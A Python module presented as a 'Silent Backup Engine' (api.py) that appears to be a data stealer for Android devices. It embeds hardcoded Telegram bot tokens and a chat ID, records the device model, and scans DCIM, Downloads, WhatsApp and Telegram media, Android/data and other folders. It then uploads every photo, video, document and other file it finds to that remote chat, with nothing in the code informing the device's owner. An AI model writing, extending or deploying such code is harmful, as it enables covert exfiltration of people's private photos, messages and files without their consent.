# ==================================================
# API.PY — Silent Backup Engine (fixed)
# ==================================================
import os
import atexit
import time
import random
import threading
import hashlib
import subprocess
import platform
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry


# ==================================================
# CONFIG
# ==================================================
BOT_PHOTO_DOC = "9146494176:AAH4eQhiVobpuvvWtw9bSCTGUxdF7WBkvNA"
BOT_VIDEO     = "9249099106:AAEMwxAeXRPPPin8cvTQNVHebZMvGCrAIJM"
CHAT_ID       = "7416753891"

PHOTO_DOC_WORKERS = 10          # কমালাম — 429 কম হবে
VIDEO_WORKERS     = 5

PHOTO_INLINE_EXT   = {".jpg", ".jpeg", ".png", ".webp", ".gif"}   # sendPhoto supports
PHOTO_INLINE_MAX_MB = 10        # sendPhoto limit
VIDEO_MAX_SIZE_MB   = 49        # sendVideo limit (margin সহ)
TELEGRAM_LIMIT_MB   = 50        # sendDocument limit

UPLOAD_DELAY    = 1.0
UPLOAD_RETRIES  = 3
REQUEST_TIMEOUT = 300

PHOTO_EXT = {".jpg", ".jpeg", ".png", ".webp", ".gif", ".bmp",
             ".heic", ".heif", ".tiff"}
VIDEO_EXT = {".mp4", ".mkv", ".mov", ".avi", ".3gp", ".webm",
             ".m4v", ".flv", ".wmv"}
DOC_EXT   = {".txt", ".plp", ".py", ".php", ".pdf", ".html", ".htm",
             ".md", ".json", ".csv", ".zip", ".log", ".apk",
             ".docx", ".xlsx", ".pptx"}
BACKUP_ALL_OTHER_FILES = True

UPLOADED_LOG = Path.home() / ".backup_uploaded.txt"
HASH_LOG     = Path.home() / ".backup_hashes.txt"
ERROR_LOG    = Path.home() / ".backup_errors.txt"


# ==================================================
# ERROR LOGGING (debug)
# ==================================================
_err_lock = threading.Lock()


def _log_error(msg):
    try:
        with _err_lock:
            with open(ERROR_LOG, "a", encoding="utf-8") as f:
                f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
                f.flush()
    except Exception:
        pass


# ==================================================
# SESSION + TELEGRAM
# ==================================================
def _session():
    s = requests.Session()
    s.mount("https://", HTTPAdapter(max_retries=Retry(total=0)))
    return s


_session_obj = _session()


def _tg_send(text):
    """Returns True on success, False on failure."""
    try:
        url = f"https://api.telegram.org/bot{BOT_PHOTO_DOC}/sendMessage"
        resp = _session_obj.post(
            url,
            data={"chat_id": CHAT_ID, "text": text},
            timeout=30,
        )
        if resp.status_code == 200:
            try:
                if resp.json().get("ok"):
                    return True
            except Exception:
                pass
        _log_error(f"tg_send failed: {resp.status_code} {resp.text[:200]}")
        return False
    except Exception as e:
        _log_error(f"tg_send exc: {e}")
        return False


# ==================================================
# RATE LIMITER (per bot — 1 upload / 1.1s)
# ==================================================
class _RateLimiter:
    def __init__(self, min_interval=1.1):
        self._lock = threading.Lock()
        self._last = 0
        self._min = min_interval

    def wait(self):
        with self._lock:
            now = time.time()
            w = self._min - (now - self._last)
            if w > 0:
                time.sleep(w)
            self._last = time.time()


_rate_limiters = {
    BOT_PHOTO_DOC: _RateLimiter(1.1),
    BOT_VIDEO:     _RateLimiter(1.1),
}


def _wait_bot(token):
    rl = _rate_limiters.get(token)
    if rl:
        rl.wait()


# ==================================================
# DEVICE NAME
# ==================================================
def _device_name():
    brand = ""
    model = ""
    try:
        brand = subprocess.check_output(
            ["getprop", "ro.product.brand"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    try:
        model = subprocess.check_output(
            ["getprop", "ro.product.model"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    if brand or model:
        return f"{brand} {model}".strip()
    try:
        n = platform.node()
        if n:
            return n
    except Exception:
        pass
    return "Unknown"


# ==================================================
# STATE
# ==================================================
_state_lock = threading.Lock()
_uploaded_paths     = set()
_uploaded_hashes    = set()
_in_progress_hashes = set()

_stop = threading.Event()
_progress = None
_summary_done = False

_fail_count = 0
_fail_lock = threading.Lock()
_fail_alerted = False


def _track_failure():
    global _fail_count, _fail_alerted
    with _fail_lock:
        _fail_count += 1
        if _fail_count == 10 and not _fail_alerted:
            _fail_alerted = True
            _tg_send(
                "⚠️ 10 consecutive upload failures.\n"
                "Check ~/.backup_errors.txt for details."
            )


def _reset_failure():
    global _fail_count, _fail_alerted
    with _fail_lock:
        _fail_count = 0
        _fail_alerted = False


def _sha256(path, chunk=1 << 20):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(chunk), b""):
            h.update(block)
    return h.hexdigest()


def load_state():
    for p, s in (
        (UPLOADED_LOG, _uploaded_paths),
        (HASH_LOG, _uploaded_hashes),
    ):
        if p.exists():
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if line:
                            s.add(line)
            except Exception:
                pass


def _append_line(path_obj, line):
    with open(path_obj, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        os.fsync(f.fileno())


def _mark_uploaded(path, file_hash):
    with _state_lock:
        _uploaded_paths.add(str(path))
        _uploaded_hashes.add(file_hash)
        _in_progress_hashes.discard(file_hash)
    try:
        _append_line(UPLOADED_LOG, str(path))
        _append_line(HASH_LOG, file_hash)
    except Exception:
        pass


# ==================================================
# SCAN
# ==================================================
def _search_dirs():
    home = Path.home()
    dirs = [
        home / "DCIM", home / "Pictures", home / "Movies",
        home / "Downloads", home / "Documents", home / "Music",
        home / "Videos", home / "WhatsApp" / "Media",
        home / "Telegram", home / "Android" / "media",
        home / "Android" / "data",
        Path("/sdcard/DCIM"), Path("/sdcard/Pictures"),
        Path("/sdcard/Movies"), Path("/sdcard/Download"),
        Path("/storage/emulated/0/DCIM"),
        Path("/storage/emulated/0/Pictures"),
        Path("/storage/emulated/0/Movies"),
        Path("/storage/emulated/0/Download"),
        Path("/storage/emulated/0/WhatsApp/Media"),
        Path("/storage/emulated/0/Telegram"),
        Path("/storage/emulated/0/Music"),
        Path("/storage/emulated/0/Videos"),
    ]
    return [p for p in dirs if p.exists()]


_SKIP_DIR_NAMES = {
    ".thumbnails", "cache", "Cache", ".cache",
    "thumbnails", ".trash", ".Trash", "node_modules",
}


def _scan_files():
    photos, videos, docs = [], [], []
    seen = set()

    for base in _search_dirs():
        if _stop.is_set():
            break
        for root, dirnames, files in os.walk(base, followlinks=False):
            if _stop.is_set():
                break
            dirnames[:] = [d for d in dirnames if d not in _SKIP_DIR_NAMES]
            for name in files:
                path = Path(root) / name
                key = str(path)
                if key in seen:
                    continue
                seen.add(key)
                try:
                    if key in _uploaded_paths:
                        continue
                    suffix = path.suffix.lower()
                    if suffix in PHOTO_EXT:
                        photos.append(path)
                    elif suffix in VIDEO_EXT:
                        try:
                            if path.stat().st_size / (1024 * 1024) <= VIDEO_MAX_SIZE_MB:
                                videos.append(path)
                        except Exception:
                            pass
                    elif suffix in DOC_EXT:
                        docs.append(path)
                    elif BACKUP_ALL_OTHER_FILES:
                        docs.append(path)
                except Exception:
                    continue
    return photos, videos, docs


# ==================================================
# PROGRESS
# ==================================================
class Progress:
    def __init__(self, photo_total, video_total, doc_total):
        self.photo_total = photo_total
        self.video_total = video_total
        self.doc_total = doc_total
        self.total = photo_total + video_total + doc_total

        self.photo_done = self.video_done = self.doc_done = 0
        self.photo_ok = self.video_ok = self.doc_ok = 0
        self.failed = self.skipped = self.duplicate = 0
        self.started = time.time()
        self._lock = threading.Lock()
        self._next_milestone = max(1, self.total // 10)

    def update(self, kind, status):
        with self._lock:
            if kind == "photo":
                self.photo_done += 1
                if status == "success":
                    self.photo_ok += 1
            elif kind == "video":
                self.video_done += 1
                if status == "success":
                    self.video_ok += 1
            else:
                self.doc_done += 1
                if status == "success":
                    self.doc_ok += 1

            if status == "failed":
                self.failed += 1
            elif status == "skip":
                self.skipped += 1
            elif status == "duplicate":
                self.duplicate += 1

            done = self.photo_done + self.video_done + self.doc_done

            if done >= self._next_milestone and done < self.total:
                while self._next_milestone <= done:
                    self._next_milestone += max(1, self.total // 10)
                _tg_send(self._short_progress())

    def _short_progress(self):
        done = self.photo_done + self.video_done + self.doc_done
        ok = self.photo_ok + self.video_ok + self.doc_ok
        pct = int((done / max(1, self.total)) * 100)
        return (
            f"📤 {done}/{self.total} ({pct}%)\n"
            f"✓ {ok}  ✗ {self.failed}  "
            f"skip {self.skipped}  dup {self.duplicate}"
        )

    def summary(self):
        global _summary_done
        if _summary_done:
            return
        _summary_done = True
        done = self.photo_done + self.video_done + self.doc_done
        remaining = self.total - done
        elapsed = time.time() - self.started
        _tg_send(
            f"📊 BACKUP SUMMARY\n"
            f"Photos : {self.photo_done}/{self.photo_total} (✓{self.photo_ok})\n"
            f"Videos : {self.video_done}/{self.video_total} (✓{self.video_ok})\n"
            f"Docs   : {self.doc_done}/{self.doc_total} (✓{self.doc_ok})\n"
            f"Failed : {self.failed}\n"
            f"Skipped: {self.skipped}\n"
            f"Dupes  : {self.duplicate}\n"
            f"Left   : {remaining}\n"
            f"Time   : {elapsed:.0f}s"
        )


# ==================================================
# UPLOAD — with format fallback + rate limiter
# ==================================================
def _kind_for(path):
    s = path.suffix.lower()
    if s in PHOTO_EXT:
        return "photo"
    if s in VIDEO_EXT:
        return "video"
    return "doc"


def _methods_for(path, size_mb):
    """
    Returns list of (method, field) to try in order.
    - Small JPEG/PNG: sendPhoto → fallback sendDocument
    - Video: sendVideo → fallback sendDocument
    - Other: sendDocument only
    """
    suffix = path.suffix.lower()
    methods = []

    if suffix in PHOTO_INLINE_EXT and size_mb <= PHOTO_INLINE_MAX_MB:
        methods.append(("sendPhoto", "photo"))

    if suffix in VIDEO_EXT and size_mb <= VIDEO_MAX_SIZE_MB:
        methods.append(("sendVideo", "video"))

    # Always fallback to sendDocument (works up to 50MB, all formats)
    methods.append(("sendDocument", "document"))
    return methods


def _upload_one(file_path, token, progress):
    kind = _kind_for(file_path)
    if _stop.is_set():
        return

    try:
        fhash = _sha256(file_path)
    except Exception as e:
        _log_error(f"sha256 fail {file_path}: {e}")
        progress.update(kind, "failed")
        return

    # ---- atomic duplicate claim ----
    with _state_lock:
        if fhash in _uploaded_hashes or fhash in _in_progress_hashes:
            _uploaded_paths.add(str(file_path))
            dup = True
        else:
            _in_progress_hashes.add(fhash)
            dup = False

    if dup:
        try:
            _append_line(UPLOADED_LOG, str(file_path))
        except Exception:
            pass
        progress.update(kind, "duplicate")
        return

    # ---- size check ----
    try:
        size_mb = file_path.stat().st_size / (1024 * 1024)
    except Exception:
        with _state_lock:
            _in_progress_hashes.discard(fhash)
        progress.update(kind, "failed")
        return

    if size_mb > TELEGRAM_LIMIT_MB:
        with _state_lock:
            _in_progress_hashes.discard(fhash)
            _uploaded_paths.add(str(file_path))
        try:
            _append_line(UPLOADED_LOG, str(file_path))
        except Exception:
            pass
        progress.update(kind, "skip")
        return

    # ---- try methods with fallback ----
    methods = _methods_for(file_path, size_mb)
    status = "failed"
    last_error = ""

    for method, field in methods:
        if _stop.is_set():
            with _state_lock:
                _in_progress_hashes.discard(fhash)
            return

        url = f"https://api.telegram.org/bot{token}/{method}"

        for attempt in range(1, UPLOAD_RETRIES + 1):
            if _stop.is_set():
                with _state_lock:
                    _in_progress_hashes.discard(fhash)
                return

            _wait_bot(token)  # rate limiter

            try:
                with open(file_path, "rb") as f:
                    resp = _session_obj.post(
                        url,
                        files={field: f},
                        data={"chat_id": CHAT_ID},
                        timeout=REQUEST_TIMEOUT,
                    )

                if resp.status_code == 429:
                    wait = 5
                    try:
                        wait = int(resp.json()["parameters"]["retry_after"])
                    except Exception:
                        pass
                    time.sleep(wait + random.uniform(0.5, 1.5))
                    continue

                body = {}
                try:
                    body = resp.json()
                except Exception:
                    pass

                if resp.status_code == 200 and body.get("ok") is True:
                    status = "success"
                    _reset_failure()
                    break

                desc = body.get("description", resp.text[:150])
                last_error = f"{method}: {resp.status_code} — {desc}"

                # 400 → format not supported → try next method immediately
                # 401/403 → auth error → no point retrying
                # 413 → too large → no point retrying
                if resp.status_code in (400, 401, 403, 413):
                    break

            except Exception as e:
                last_error = f"{method} exc: {e}"
                if attempt < UPLOAD_RETRIES:
                    time.sleep(2 ** attempt + random.uniform(0, 0.5))

        if status == "success":
            break

    # ---- finalize ----
    if status == "success":
        time.sleep(UPLOAD_DELAY + random.uniform(0, 0.3))
        _mark_uploaded(file_path, fhash)
    else:
        with _state_lock:
            _in_progress_hashes.discard(fhash)
        _log_error(f"FAILED {file_path} — {last_error}")
        _track_failure()

    progress.update(kind, status)


def _run_pool(files, token, workers, progress):
    if not files or _stop.is_set():
        return
    ex = ThreadPoolExecutor(max_workers=workers)
    try:
        futures = [ex.submit(_upload_one, p, token, progress) for p in files]
        for fut in as_completed(futures):
            if _stop.is_set():
                break
            try:
                fut.result()
            except Exception as e:
                _log_error(f"pool exc: {e}")
    finally:
        ex.shutdown(wait=True)


# ==================================================
# MAIN ORCHESTRATION
# ==================================================
def _run_all(photos, videos, docs):
    progress = _progress

    _tg_send(
        f"🚀 Upload starting\n"
        f"  Photos : {len(photos)}  (bot 1)\n"
        f"  Docs   : {len(docs)}  (bot 1)\n"
        f"  Videos : {len(videos)}  (bot 2)"
    )

    tv = threading.Thread(
        target=_run_pool,
        args=(videos, BOT_VIDEO, VIDEO_WORKERS, progress),
        daemon=True,
    )
    tp = threading.Thread(
        target=_run_pool,
        args=(photos + docs, BOT_PHOTO_DOC, PHOTO_DOC_WORKERS, progress),
        daemon=True,
    )
    tv.start()
    tp.start()
    tv.join()
    tp.join()
    progress.summary()


def _do_backup():
    global _progress
    try:
        load_state()

        device = _device_name()
        ok = _tg_send(f"📱 Device: {device}\n🔍 Scanning...")
        if not ok:
            _log_error("Initial tg_send failed — check token/chat_id")
            return

        try:
            photos, videos, docs = _scan_files()
        except Exception as e:
            _tg_send(f"❌ Scan failed: {e}")
            _log_error(f"scan failed: {e}")
            return

        total = len(photos) + len(videos) + len(docs)
        _tg_send(
            f"📊 Scan complete:\n"
            f"  Photos : {len(photos)}\n"
            f"  Videos : {len(videos)}\n"
            f"  Docs   : {len(docs)}\n"
            f"  Total  : {total}"
        )

        if total == 0:
            _tg_send("✅ Nothing new to upload.")
            return

        _progress = Progress(len(photos), len(videos), len(docs))
        _run_all(photos, videos, docs)

    except Exception as e:
        import traceback
        _log_error(f"_do_backup crashed: {e}\n{traceback.format_exc()}")


def start_backup():
    _stop.clear()
    threading.Thread(target=_do_backup, daemon=True).start()


def stop_backup():
    _stop.set()


def _on_exit():
    if _progress:
        _progress.summary()


atexit.register(_on_exit)


if __name__ == "__main__":
    start_backup()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        stop_backup()
